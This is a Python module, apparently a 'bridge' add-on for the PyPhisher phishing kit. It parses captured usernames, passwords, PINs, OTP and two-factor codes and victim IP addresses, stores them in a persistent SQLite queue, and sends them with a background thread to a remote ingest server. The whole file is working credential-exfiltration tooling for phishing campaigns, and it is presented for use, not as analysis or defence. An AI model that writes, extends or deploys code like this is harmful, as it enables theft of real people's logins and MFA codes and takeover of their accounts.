"""HexPhish bridge — offline-first event queue + sender for the HexPhish Cloud ingest API.

Self-contained (Python standard library only) so the exact same file can be copied
into a PyPhisher checkout as ``files/hexphish_bridge.py`` and imported from there.

Author: hexvora777
"""
from __future__ import annotations

import hashlib
import ipaddress
import json
import os
import re
import sqlite3
import threading
import time
from contextlib import contextmanager
from datetime import datetime, timezone
from pathlib import Path
from urllib import error as urlerror
from urllib import request as urlrequest

VERSION = "2.0.0"
DEFAULT_SOURCE = "pyphisher"
DEFAULT_FLUSH_INTERVAL = 15
MAX_BACKOFF_SECONDS = 300

# ---------------------------------------------------------------- helpers


def now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


def _log_stderr(message: str) -> None:
    try:
        print(message, flush=True)
    except Exception:
        pass


# ---------------------------------------------------------------- config


def load_config(path: str | os.PathLike | None = None) -> dict:
    """Load bridge config from a JSON file + environment overrides."""
    config_path = Path(path).expanduser() if path else None
    if config_path is None:
        env_path = os.environ.get("HEXPHISH_CONFIG")
        config_path = Path(env_path).expanduser() if env_path else None

    cfg: dict = {
        "worker_url": "",
        "ingest_token": "",
        "campaign": "",
        "target": "",
        "source": DEFAULT_SOURCE,
        "variant": "",
        "enabled": True,
        "queue_path": "",
        "flush_interval": DEFAULT_FLUSH_INTERVAL,
        "timeout": 15,
    }

    if config_path and config_path.is_file():
        try:
            data = json.loads(config_path.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                cfg.update({k: v for k, v in data.items() if not k.startswith("_")})
        except (OSError, json.JSONDecodeError) as exc:
            _log_stderr(f"[hexphish] could not read config {config_path}: {exc}")

    env_map = {
        "HEXPHISH_WORKER_URL": "worker_url",
        "HEXPHISH_INGEST_TOKEN": "ingest_token",
        "HEXPHISH_CAMPAIGN": "campaign",
        "HEXPHISH_TARGET": "target",
        "HEXPHISH_SOURCE": "source",
        "HEXPHISH_QUEUE_PATH": "queue_path",
    }
    for env_key, cfg_key in env_map.items():
        value = os.environ.get(env_key)
        if value:
            cfg[cfg_key] = value

    if isinstance(cfg.get("enabled"), str):
        cfg["enabled"] = cfg["enabled"].strip().lower() not in ("0", "false", "no", "off")

    cfg["worker_url"] = str(cfg.get("worker_url") or "").strip().rstrip("/")
    if cfg["worker_url"] and not re.match(r"^https?://", cfg["worker_url"]):
        cfg["worker_url"] = "https://" + cfg["worker_url"]
    cfg["ingest_token"] = str(cfg.get("ingest_token") or "").strip()
    cfg["campaign"] = str(cfg.get("campaign") or "").strip()
    cfg["target"] = str(cfg.get("target") or "").strip()
    cfg["source"] = str(cfg.get("source") or DEFAULT_SOURCE).strip() or DEFAULT_SOURCE
    cfg["variant"] = str(cfg.get("variant") or "").strip()

    if not cfg.get("queue_path"):
        base_dir = config_path.parent if config_path else Path.cwd()
        cfg["queue_path"] = str(base_dir / "hexphish_queue.db")
    else:
        cfg["queue_path"] = str(Path(str(cfg["queue_path"])).expanduser())

    try:
        cfg["flush_interval"] = max(2.0, float(cfg.get("flush_interval") or DEFAULT_FLUSH_INTERVAL))
    except (TypeError, ValueError):
        cfg["flush_interval"] = DEFAULT_FLUSH_INTERVAL
    try:
        cfg["timeout"] = max(1.0, float(cfg.get("timeout") or 15))
    except (TypeError, ValueError):
        cfg["timeout"] = 15

    cfg["_config_path"] = str(config_path) if config_path else ""
    return cfg


# ---------------------------------------------------------------- parsing

_LABEL_RE = re.compile(r"^\s*\[?([A-Za-z0-9 _-]{1,40})\]?\s*[:=]\s*(.*?)\s*$")
_USERNAME_KEYS = {
    "username", "user", "userid", "email", "emailaddress", "login",
    "phone", "phonenumber", "number", "mobile", "id", "account", "name",
}
_PASSWORD_KEYS = {"password", "pass", "passwd", "pwd", "pin", "secret", "passcode"}
_OTP_KEYS = {"otp", "code", "verificationcode", "verifycode", "2fa", "mfa", "authcode", "token"}
_IPV4_RE = re.compile(r"(?<![\d.])(?:\d{1,3}\.){3}\d{1,3}(?![\d.])")


def _normalize_key(key: str) -> str:
    return re.sub(r"[^a-z0-9]", "", key.lower())


def parse_credential(raw: str) -> dict:
    """Extract username/password from PyPhisher-style captured text.

    Handles lines like ``[username]: alice@example.com``, ``Password: x``,
    ``[Email] : x`` and plain two-line username/password dumps.
    """
    text = "" if raw is None else str(raw)
    fields: dict[str, str] = {}
    unlabeled: list[str] = []

    for line in text.splitlines():
        stripped = line.strip()
        if not stripped:
            continue
        match = _LABEL_RE.match(stripped)
        if match and _normalize_key(match.group(1)):
            key = _normalize_key(match.group(1))
            value = match.group(2).strip()
            if value and key not in fields:
                fields[key] = value
        else:
            unlabeled.append(stripped)

    username = ""
    password = ""
    otp = ""
    for key, value in fields.items():
        if not username and key in _USERNAME_KEYS:
            username = value
        elif not password and key in _PASSWORD_KEYS:
            password = value
        elif not otp and key in _OTP_KEYS:
            otp = value

    if not username and unlabeled:
        username = unlabeled[0]
    if not password and not otp and len(unlabeled) > 1:
        password = unlabeled[1]
    if not otp and len(unlabeled) > 2 and password:
        otp = unlabeled[2]

    extra = {
        key: value
        for key, value in fields.items()
        if value not in (username, password)
    }
    return {
        "username": username[:1000],
        "password": password[:1000],
        "otp": otp[:200],
        "extra": extra,
    }


def parse_ip(raw: str) -> str:
    """Extract an IPv4/IPv6 address from PyPhisher's ip.txt output."""
    text = "" if raw is None else str(raw)
    match = _IPV4_RE.search(text)
    if match:
        try:
            return str(ipaddress.ip_address(match.group(0)))
        except ValueError:
            return match.group(0)[:64]
    for token in re.findall(r"[0-9A-Fa-f:]{2,45}", text):
        if token.count(":") >= 2:
            try:
                return str(ipaddress.ip_address(token))
            except ValueError:
                continue
    for line in text.splitlines():
        stripped = line.strip()
        if stripped:
            # strip a leading "[ip]:" style label if present
            label = _LABEL_RE.match(stripped)
            value = (label.group(2) if label else stripped).strip()
            if value:
                return value[:64]
    return ""


def _dedupe_hash(kind: str, campaign: str, target: str, username: str, password: str,
                 ip: str, raw: str, otp: str = "") -> str:
    joined = "\x1f".join(
        [kind or "", campaign or "", target or "", username or "", password or "", ip or "", raw or "", otp or ""]
    )
    return hashlib.sha256(joined.encode("utf-8", "replace")).hexdigest()


# ---------------------------------------------------------------- queue


class Queue:
    """SQLite-backed persistent outbox (survives crashes and offline periods)."""

    def __init__(self, path: str | os.PathLike):
        self.path = str(Path(path).expanduser())
        Path(self.path).parent.mkdir(parents=True, exist_ok=True)
        self._lock = threading.RLock()
        self._init_db()

    @contextmanager
    def _db(self):
        conn = sqlite3.connect(self.path, timeout=20)
        conn.row_factory = sqlite3.Row
        try:
            yield conn
            conn.commit()
        finally:
            conn.close()

    def _init_db(self) -> None:
        with self._lock, self._db() as conn:
            try:
                conn.execute("PRAGMA journal_mode=WAL")
            except sqlite3.DatabaseError:
                pass
            conn.execute(
                """
                CREATE TABLE IF NOT EXISTS queue (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    created_at TEXT NOT NULL,
                    kind TEXT NOT NULL,
                    campaign TEXT NOT NULL DEFAULT '',
                    target TEXT NOT NULL DEFAULT '',
                    username TEXT NOT NULL DEFAULT '',
                    password TEXT NOT NULL DEFAULT '',
                    ip TEXT NOT NULL DEFAULT '',
                    raw TEXT NOT NULL DEFAULT '',
                    otp TEXT NOT NULL DEFAULT '',
                    variant TEXT NOT NULL DEFAULT '',
                    fp TEXT NOT NULL DEFAULT '',
                    meta TEXT NOT NULL DEFAULT '',
                    source TEXT NOT NULL DEFAULT '',
                    dedupe TEXT NOT NULL UNIQUE,
                    attempts INTEGER NOT NULL DEFAULT 0,
                    next_attempt_at REAL NOT NULL DEFAULT 0,
                    sent INTEGER NOT NULL DEFAULT 0,
                    sent_at TEXT NOT NULL DEFAULT '',
                    last_error TEXT NOT NULL DEFAULT ''
                )
                """
            )
            conn.execute(
                "CREATE INDEX IF NOT EXISTS idx_queue_pending ON queue(sent, next_attempt_at)"
            )
            # Migrate queues created by HexPhish v1 (no-op when columns already exist).
            existing = {row[1] for row in conn.execute("PRAGMA table_info(queue)").fetchall()}
            for column in ("otp", "variant", "fp", "meta"):
                if column not in existing:
                    conn.execute(f"ALTER TABLE queue ADD COLUMN {column} TEXT NOT NULL DEFAULT ''")

    def enqueue(self, event: dict) -> bool:
        """Insert an event unless an identical one is already queued/sent."""
        dedupe = _dedupe_hash(
            event.get("kind", ""),
            event.get("campaign", ""),
            event.get("target", ""),
            event.get("username", ""),
            event.get("password", ""),
            event.get("ip", ""),
            event.get("raw", ""),
            event.get("otp", ""),
        )
        meta = event.get("meta", "")
        if isinstance(meta, (dict, list)):
            meta = json.dumps(meta, ensure_ascii=False, separators=(",", ":"))
        with self._lock, self._db() as conn:
            cursor = conn.execute(
                """
                INSERT OR IGNORE INTO queue
                    (created_at, kind, campaign, target, username, password, ip, raw, otp, variant, fp, meta, source, dedupe)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                (
                    now_iso(),
                    str(event.get("kind") or "credential"),
                    str(event.get("campaign") or ""),
                    str(event.get("target") or ""),
                    str(event.get("username") or ""),
                    str(event.get("password") or ""),
                    str(event.get("ip") or ""),
                    str(event.get("raw") or "")[:8000],
                    str(event.get("otp") or "")[:200],
                    str(event.get("variant") or "")[:32],
                    str(event.get("fp") or "")[:128],
                    str(meta or "")[:8000],
                    str(event.get("source") or DEFAULT_SOURCE),
                    dedupe,
                ),
            )
            return cursor.rowcount > 0

    def due(self, limit: int = 50, now: float | None = None) -> list[dict]:
        now = time.time() if now is None else now
        with self._lock, self._db() as conn:
            rows = conn.execute(
                """
                SELECT * FROM queue
                WHERE sent = 0 AND next_attempt_at <= ?
                ORDER BY id ASC LIMIT ?
                """,
                (now, int(limit)),
            ).fetchall()
            return [dict(row) for row in rows]

    def mark_sent(self, row_id: int) -> None:
        with self._lock, self._db() as conn:
            conn.execute(
                "UPDATE queue SET sent = 1, sent_at = ?, last_error = '' WHERE id = ?",
                (now_iso(), int(row_id)),
            )

    def mark_failed(self, row_id: int, attempts: int, error: str, now: float | None = None) -> None:
        now = time.time() if now is None else now
        backoff = min(MAX_BACKOFF_SECONDS, 5 * (2 ** min(int(attempts), 6)))
        with self._lock, self._db() as conn:
            conn.execute(
                "UPDATE queue SET attempts = ?, next_attempt_at = ?, last_error = ? WHERE id = ?",
                (int(attempts), now + backoff, str(error)[:500], int(row_id)),
            )

    def stats(self) -> dict:
        with self._lock, self._db() as conn:
            row = conn.execute(
                """
                SELECT
                    COUNT(*) AS total,
                    COALESCE(SUM(CASE WHEN sent = 0 THEN 1 ELSE 0 END), 0) AS pending,
                    COALESCE(SUM(CASE WHEN sent = 1 THEN 1 ELSE 0 END), 0) AS sent,
                    COALESCE(SUM(CASE WHEN sent = 0 AND attempts > 0 THEN 1 ELSE 0 END), 0) AS failing
                FROM queue
                """
            ).fetchone()
            return {key: int(row[key] or 0) for key in ("total", "pending", "sent", "failing")}

    def pending_events(self, limit: int = 20) -> list[dict]:
        with self._lock, self._db() as conn:
            rows = conn.execute(
                "SELECT * FROM queue WHERE sent = 0 ORDER BY id ASC LIMIT ?", (int(limit),)
            ).fetchall()
            return [dict(row) for row in rows]


# ---------------------------------------------------------------- sender


def post_event(cfg: dict, event: dict) -> int:
    """POST one event to the Worker ingest API. Raises on HTTP/network errors."""
    url = cfg["worker_url"].rstrip("/") + "/api/ingest"
    payload = {
        "kind": event.get("kind") or "credential",
        "campaign": event.get("campaign") or "",
        "target": event.get("target") or "",
        "username": event.get("username") or "",
        "password": event.get("password") or "",
        "otp": event.get("otp") or "",
        "variant": event.get("variant") or "",
        "ip": event.get("ip") or "",
        "raw": event.get("raw") or "",
        "source": event.get("source") or DEFAULT_SOURCE,
    }
    if event.get("fp"):
        payload["fp"] = event.get("fp")
    meta_raw = event.get("meta")
    if meta_raw:
        try:
            meta_obj = json.loads(meta_raw) if isinstance(meta_raw, str) else meta_raw
            if isinstance(meta_obj, dict):
                payload["meta"] = meta_obj
        except (TypeError, ValueError):
            pass
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8", "replace")
    request = urlrequest.Request(
        url,
        data=data,
        method="POST",
        headers={
            "Content-Type": "application/json; charset=utf-8",
            "Authorization": "Bearer " + cfg.get("ingest_token", ""),
            "User-Agent": f"hexphish-bridge/{VERSION}",
            "Accept": "application/json",
        },
    )
    with urlrequest.urlopen(request, timeout=float(cfg.get("timeout", 15))) as response:
        return int(response.status)


def flush(cfg: dict, queue: Queue, limit: int = 50, log=None) -> dict:
    """Send due events. Never raises for network errors; records them for retry."""
    result = {"sent": 0, "failed": 0, "skipped": False}
    if not cfg.get("enabled", True):
        result["skipped"] = True
        result["reason"] = "disabled"
        return result
    if not cfg.get("worker_url") or not cfg.get("ingest_token"):
        result["skipped"] = True
        result["reason"] = "missing worker_url or ingest_token"
        return result

    for row in queue.due(limit):
        try:
            status = post_event(cfg, row)
            if 200 <= status < 300:
                queue.mark_sent(row["id"])
                result["sent"] += 1
            else:
                raise RuntimeError(f"HTTP {status}")
        except urlerror.HTTPError as exc:
            result["failed"] += 1
            queue.mark_failed(row["id"], row["attempts"] + 1, f"HTTP {exc.code}: {exc.reason}")
            try:
                exc.close()
            except Exception:
                pass
            if log:
                log(f"[hexphish] ingest rejected: HTTP {exc.code} ({exc.reason})")
            # 4xx (except 429) is unlikely to fix itself quickly; still retried with backoff.
            if exc.code in (401, 403):
                break
        except Exception as exc:  # URLError, timeout, OSError, bad URL, etc.
            result["failed"] += 1
            queue.mark_failed(row["id"], row["attempts"] + 1, str(exc))
            if log:
                log(f"[hexphish] ingest offline/failed: {exc} (queued for retry)")
            # Network likely down: don't try the rest of the batch now.
            break
    return result


# ---------------------------------------------------------------- engine


class Bridge:
    """High-level API used by both the CLI and the patched PyPhisher process."""

    def __init__(self, config_path: str | os.PathLike | None = None, config: dict | None = None):
        self.cfg = config if config is not None else load_config(config_path)
        self.queue = Queue(self.cfg["queue_path"])
        self._stop = threading.Event()
        self._flusher: threading.Thread | None = None
        self._log = _log_stderr

    # -- push helpers -------------------------------------------------

    def push_credential(self, raw: str, *, campaign: str | None = None,
                        target: str | None = None, username: str | None = None,
                        password: str | None = None, source: str | None = None) -> bool:
        text = "" if raw is None else str(raw)
        parsed = parse_credential(text)
        # Blocks that carry only a username + OTP/code are synced as their own kind.
        kind = "otp" if parsed.get("otp") and not parsed.get("password") and password is None else "credential"
        event = {
            "kind": kind,
            "campaign": self.cfg.get("campaign", "") if campaign is None else campaign,
            "target": self.cfg.get("target", "") if target is None else target,
            "username": parsed["username"] if username is None else username,
            "password": parsed["password"] if password is None else password,
            "otp": parsed.get("otp", ""),
            "variant": self.cfg.get("variant", ""),
            "ip": "",
            "raw": text[:8000],
            "source": self.cfg.get("source", DEFAULT_SOURCE) if source is None else source,
        }
        return self.queue.enqueue(event)

    def push_visit(self, raw: str, *, campaign: str | None = None, target: str | None = None,
                   ip: str | None = None, source: str | None = None) -> bool:
        text = "" if raw is None else str(raw)
        event = {
            "kind": "visit",
            "campaign": self.cfg.get("campaign", "") if campaign is None else campaign,
            "target": self.cfg.get("target", "") if target is None else target,
            "username": "",
            "password": "",
            "otp": "",
            "variant": self.cfg.get("variant", ""),
            "ip": parse_ip(text) if ip is None else ip,
            "raw": text[:8000],
            "source": self.cfg.get("source", DEFAULT_SOURCE) if source is None else source,
        }
        return self.queue.enqueue(event)

    def push_raw(self, kind: str, raw: str = "", **fields) -> bool:
        event = {
            "kind": kind or "credential",
            "campaign": fields.get("campaign", self.cfg.get("campaign", "")),
            "target": fields.get("target", self.cfg.get("target", "")),
            "username": fields.get("username", ""),
            "password": fields.get("password", ""),
            "otp": fields.get("otp", ""),
            "variant": fields.get("variant", self.cfg.get("variant", "")),
            "fp": fields.get("fp", ""),
            "meta": fields.get("meta", ""),
            "ip": fields.get("ip", ""),
            "raw": (raw or "")[:8000],
            "source": fields.get("source", self.cfg.get("source", DEFAULT_SOURCE)),
        }
        return self.queue.enqueue(event)

    # -- delivery -----------------------------------------------------

    def flush(self, limit: int = 50, log=None) -> dict:
        return flush(self.cfg, self.queue, limit=limit, log=log or self._log)

    def start_flusher(self, interval: float | None = None) -> threading.Thread:
        if self._flusher is not None and self._flusher.is_alive():
            return self._flusher
        wait = float(interval if interval is not None else self.cfg.get("flush_interval", DEFAULT_FLUSH_INTERVAL))
        wait = max(1.0, wait)
        self._stop.clear()

        def loop() -> None:
            while not self._stop.is_set():
                try:
                    self.flush()
                except Exception as exc:
                    self._log(f"[hexphish] flusher error: {exc}")
                self._stop.wait(wait)

        self._flusher = threading.Thread(target=loop, name="hexphish-flusher", daemon=True)
        self._flusher.start()
        return self._flusher

    def stop_flusher(self) -> None:
        self._stop.set()


# ---------------------------------------------------------------- module-level singleton
# Used by the patch injected into pyphisher.py: init(...) once, then
# push_credential(...) / push_visit(...) are safe no-ops when disabled.

_BRIDGE: Bridge | None = None


def init(config_path: str | os.PathLike | None = None, start_thread: bool = True) -> Bridge | None:
    global _BRIDGE
    cfg = load_config(config_path)
    if not cfg.get("enabled", True):
        _BRIDGE = None
        return None
    bridge = Bridge(config=cfg)
    if start_thread:
        bridge.start_flusher()
    _BRIDGE = bridge
    return bridge


def get_bridge() -> Bridge | None:
    return _BRIDGE


def push_credential(raw: str, **kwargs) -> bool:
    bridge = _BRIDGE
    if bridge is None:
        return False
    try:
        return bridge.push_credential(raw, **kwargs)
    except Exception as exc:
        _log_stderr(f"[hexphish] push_credential error: {exc}")
        return False


def push_visit(raw: str, **kwargs) -> bool:
    bridge = _BRIDGE
    if bridge is None:
        return False
    try:
        return bridge.push_visit(raw, **kwargs)
    except Exception as exc:
        _log_stderr(f"[hexphish] push_visit error: {exc}")
        return False


def flush_now(limit: int = 50) -> dict:
    bridge = _BRIDGE
    if bridge is None:
        return {"sent": 0, "failed": 0, "skipped": True}
    try:
        return bridge.flush(limit=limit)
    except Exception as exc:
        _log_stderr(f"[hexphish] flush error: {exc}")
        return {"sent": 0, "failed": 1, "skipped": False}
